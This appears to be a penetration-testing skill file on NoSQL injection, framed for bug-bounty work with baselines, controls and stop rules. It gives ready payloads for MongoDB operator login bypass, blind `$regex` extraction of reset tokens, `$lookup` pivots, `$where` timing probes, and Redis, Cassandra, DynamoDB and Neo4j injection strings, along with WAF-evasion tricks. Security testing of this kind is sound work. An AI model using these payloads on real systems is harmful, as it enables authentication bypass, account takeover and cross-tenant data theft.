---
name: nosql-injection
description: Operator injection and blind $regex extraction across MongoDB, Redis, Elasticsearch, DynamoDB, Cassandra, CouchDB, Neo4j
class: nosql_injection
tier: conditional
display_name: NoSQL Injection (Operator Injection, Document Store Query Flaws)
cwe:
- 943
keywords:
- nosql injection
- mongodb injection
- operator injection
- nosql
triggers:
- mongodb
- couchdb
- firebase
- nosql
- document store
- bson
- $gt
- $ne
closure: document-store queries reject operator objects and type juggling on every reachable path, or extraction is proven
---
# NoSQL Injection

## When this applies

- A JSON body field is passed into `find()`, `findOne()`, `aggregate()`, `updateOne()`, or `deleteMany()` without a per-field type cast.
- Bracket notation reaches the parser: `username[$ne]=x` under `body-parser` with `extended: true`, PHP `parse_str`, Rails `Rack::Utils.parse_nested_query`.
- GraphQL input types with `JSON`, `Object`, `Map`, or `Any` scalars — these accept operator objects that a `String!` would reject.
- A `sort`, `filter`, `projection`, or `pipeline` parameter the client controls, especially in admin tables and saved views.
- Search endpoints backed by Elasticsearch `query_string`/`simple_query_string`, or by Mongo `$text`/`$regex`.
- Any Redis, DynamoDB, Cassandra, CouchDB, or Neo4j code path where a command/query string is built by concatenation.

## Mature-program reality

The `{"$ne": null}` login bypass is largely dead where Mongoose schemas declare `password: String` — the driver casts the object to `"[object Object]"` and the query fails closed. It still lands where:

1. The schema uses `Mixed`, `strict: false`, or the raw driver with `req.body` spread into the filter.
2. The field is not in the schema at all — `findOne({ email, ...req.body })` passes unknown operator keys straight through.
3. The endpoint is a *search* rather than a login, so there is no password field to cast and the whole body becomes the filter.
4. A GraphQL `JSON` scalar or a generic "filter" input type carries the object past validation.

The genuinely under-tested surfaces in 2024-2026 are aggregation pipelines (`$lookup.from` pivots collections), `$where`/`$function` on self-hosted deployments (still enabled; deprecated in 8.0, which means it runs and logs a warning), Elasticsearch `query_string` used as an authorization filter, and blind `$regex` extraction of reset tokens — which needs no JavaScript at all and therefore survives every hardened deployment.

## Fingerprint first

| Probe | Answer | Implication |
|---|---|---|
| `{"username":"admin","password":{"$ne":""}}` | 200 + session | Operator injection, full auth bypass |
| same | 401 with `CastError` / `ValidationError` | Schema is typed; operators cast to string. Pivot to `$where`, aggregation, or another content type |
| `username[$ne]=x` on the same route | behaves like the JSON form | `extended: true` / `qs` parser — bracket notation is live |
| same | treated as literal string `"[$ne]"` | Flat parser; only JSON or dotted keys will work |
| `{"username":{"$regex":"^a"}}` | 200 vs 401 on `^b` | Boolean oracle on an untyped field — the extraction path |
| `?q=*` on a search route | all documents | Lucene `query_string` passthrough |
| `?q=role:admin` | only admins | Field-scoped filter injection — authorization bypass |

Two more tells worth one request each: a `500` naming `MongoError`/`BSONTypeError` proves the object reached the driver; a `400` naming `class-validator` or `zod` proves it did not.

## Test ladder

**Rung 1 — parser shape (2 requests).** Same semantic payload in two shapes: `{"password":{"$ne":""}}` and `password[$ne]=`. Oracle: both succeed → parser-level injection independent of JSON. Only the bracket form succeeds → the JSON route validates but the form route does not, which is itself the finding (two parsers, one policy).

**Rung 2 — operator passthrough (3 requests).** `$ne`, `$gt`, `$exists`. Oracle: 200 with a body that differs from the invalid-credential baseline. `$ne` returning 200 is auth bypass; `$gt: ""` is the same thing spelled differently and defeats a `$ne`-specific denylist. `$exists: true` tells you whether the field is present without knowing its value.

**Rung 3 — top-level operator injection.** If the app spreads input, the operator can move up a level:

```json
{"$or":[{"username":"admin"},{"username":{"$ne":null}}]}
{"username":"admin","$where":"this.role=='admin'"}
{"username":{"$in":["admin","root","administrator"]},"password":{"$gt":""}}
```

Oracle for `$or`: the response is the *first* matching document, so it will be whichever user sorts first — often an admin seeded at install. Confirm by reading a field only that user has.

**Rung 4 — blind `$regex` extraction (the highest-value rung).** With `{"username":"admin","password":{"$regex":"^PREFIX"}}` as the oracle, walk the secret one character at a time. Binary-search the charset with `^PREFIX[a-m]` — 7 requests per character instead of 94. Target reset tokens, API keys, and remember-me selectors, not password hashes you would still have to crack. This needs no server-side JavaScript and no aggregation, so it is the one technique that survives `javascriptEnabled: false`.

**Rung 5 — aggregation pipeline injection.** `$match`, `$group`, `$sort`, and `$lookup` accept the same operator objects. The high-impact variant is `$lookup.from`:

```json
{"$lookup":{"from":"users","localField":"user_id","foreignField":"_id","as":"u"}}
```

If the pipeline is user-influenced, this joins a collection the endpoint never intended to expose — cross-tenant read without an IDOR. `$merge`/`$out` at the tail of a pipeline is a write primitive; treat it as destructive and do not run it on production.

**Rung 6 — server-side JavaScript.** `$where` and `$function` execute when `security.javascriptEnabled` is true, which is still the default; 8.0 deprecation means it runs and logs, not that it is off. Two distinct oracles:

```json
{"$where":"this.role=='admin'"}                       // returns documents — direct
{"$where":"sleep(2000)||true"}                        // timing only — sleep() returns undefined
```

`sleep()` returning falsy means zero rows come back; latency is the only signal. Do not read "no results" as "not injectable". `$function` must sit inside an expression context (`$expr`, `$project`, `$addFields`) — a top-level `$function` is silently treated as a field name and looks like a negative.

**Rung 7 — non-Mongo stores.** Only after Mongo-shaped probes fail, because each has a different oracle:

| Store | Injection | Oracle |
|---|---|---|
| Redis | `\r\n` in a concatenated `SET`/`GET` argument → RESP command smuggling | new key exists, `CONFIG GET` output, or a `SET` you can read back |
| Elasticsearch | `q=` Lucene: `*`, `role:admin`, `_exists_:password`, `-role:admin` | document count and field presence |
| Elasticsearch | `script.source` on `_update`/`_search` if inline scripts allowed | field mutation or `doc['x']` read |
| DynamoDB | PartiQL `WHERE username = 'x' OR '1'='1'` when concatenated | item count |
| Cassandra | `' OR '1'='1' ALLOW FILTERING --` in concatenated CQL | row count; no sleep primitive |
| CouchDB | Mango `{"password":{"$gt":""}}` on `_find` | 200 with docs; also check `_users/_all_docs` unauthenticated |
| Neo4j | `x'}) RETURN u UNION MATCH (u:User) RETURN u //` | extra nodes; `apoc.load.json` for SSRF if APOC is unrestricted |

### Non-obvious techniques

- **Duplicate-key parser differential.** `{"password":"x","password":{"$ne":""}}` — `JSON.parse` keeps the last value, but some WAF JSON validators and some Go decoders keep the first. The WAF sees a string, the driver sees an operator. One request decides.
- **Unicode-escaped operator keys.** `{"\u0024ne":""}` and `{"\u0024regex":"^a"}` survive WAF rules that match the literal `$`, because the JSON parser unescapes after inspection. Pair with `\u0024where`.
- **Dotted-key vs nested-object.** `{"a.b":"c"}` and `{"a":{"b":"c"}}` are equivalent to Mongo but not to sanitizers. If one is stripped, send the other.
- **`$not` wrapping to defeat a `$ne` denylist.** `{"field":{"$not":{"$eq":"x"}}}` reaches the same predicate through an operator nobody blocked.
- **`$regex` with `$options:"i"`** widens a case-sensitive match and turns a near-miss into a hit during extraction.

### Stop rules

- `$ne`, `$gt`, `$in`, and `$regex` all return the same validation error naming the field type → typed schema, operators dead on that route. Move to aggregation or `$where`; do not try a sixth operator.
- Both content types produce identical results and a `400` from the validator → the body is schema-validated before the query. Stop.
- `$where` returns a `$where is not allowed` error (Atlas) → the platform blocks it; do not spend on JavaScript gadgets.

## Verification discipline

- **Baseline** is a wrong password (`{"username":"admin","password":"wrong"}`) returning 401. The true probe must return 200 *and* a body that differs from baseline in the same way a real login does — a session cookie, a token, a redirect to `/dashboard`.
- **Control** for `$regex` extraction: a deliberately wrong prefix (`^ZZZ`) must return 401 on every iteration. If it ever returns 200, your oracle is noise.
- A 200 with an empty body, or a 500 with a Mongo stack trace, is not auth bypass. The session artifact is.
- For `$where` timing: 3 baseline samples, 3 sleep samples, and a `sleep(0)` control. Median delta ≥ 1.5 s with the control at baseline.
- For aggregation `$lookup`: prove the joined collection contains a document the endpoint should not expose, and name the tenant boundary it crosses.
- Do not claim ReDoS (`^(a+)+$`) as impact — it is a DoS, it is usually out of scope, and it will get the report closed.

## Evidence to file

- Exchange IDs for baseline (wrong password), true probe, and false control.
- The exact JSON body or bracket-notation string, including the Content-Type that carried it.
- For extraction: the recovered prefix, the number of requests, and the final full value — redact the middle of a live secret but keep enough to prove it.
- For aggregation: the pipeline JSON and the foreign collection name.
- For `$where`: the timing distribution and the control, not a single elapsed time.
- Principal pair when the impact is cross-tenant (`register_principal`, `replay_across_principals`).

## Dead ends

- `{"$ne":null}` against any Mongoose schema that declares the field as `String` — cast to `"[object Object]"`, fails closed.
- `$where` with `this.password.match(...)` on Atlas — Atlas disables server-side JavaScript per platform policy, not per version.
- `$regex` on a hashed password — you get the hash and still need to crack it. Target tokens instead.
- Prototype pollution as a *query* primitive (`{"__proto__":{"$ne":""}}`) — most drivers copy own properties only; this belongs in `prototype_pollution`, not here.
- `$where` infinite loops and huge `$in` arrays — DoS, out of scope, and it burns the target.
- Trying Redis `CONFIG SET dir` + `SAVE` webshell through an *application* injection — you need full command execution on the Redis socket first; that is `ssrf` territory.

## Chain opportunities

| Primitive | Chains into |
|---|---|
| `nosql_auth_bypass` | session for the first user in the collection → often an admin → `broken_function_level_authorization` |
| `nosql_regex_extract` of a reset token | `account_takeover` via the reset endpoint |
| `nosql_lookup_pivot` | cross-tenant read across collections, no object ID needed |
| `nosql_where_exec` | timing/DNS side channel → `rce` if a Node driver gadget is reachable |
| `es_query_string_injection` | filter bypass on a tenant-scoped index → `idor`-equivalent impact |
| `redis_resp_smuggling` | write to a queue or cache key the app trusts → session forgery |

Record `nosql_operator_injection`, `nosql_regex_oracle`, `nosql_lookup_pivot`, and `es_filter_bypass` with the parameter and the exact operator. The `$regex` oracle is worth recording even at zero immediate impact — it converts any future leaked username into a token dump.
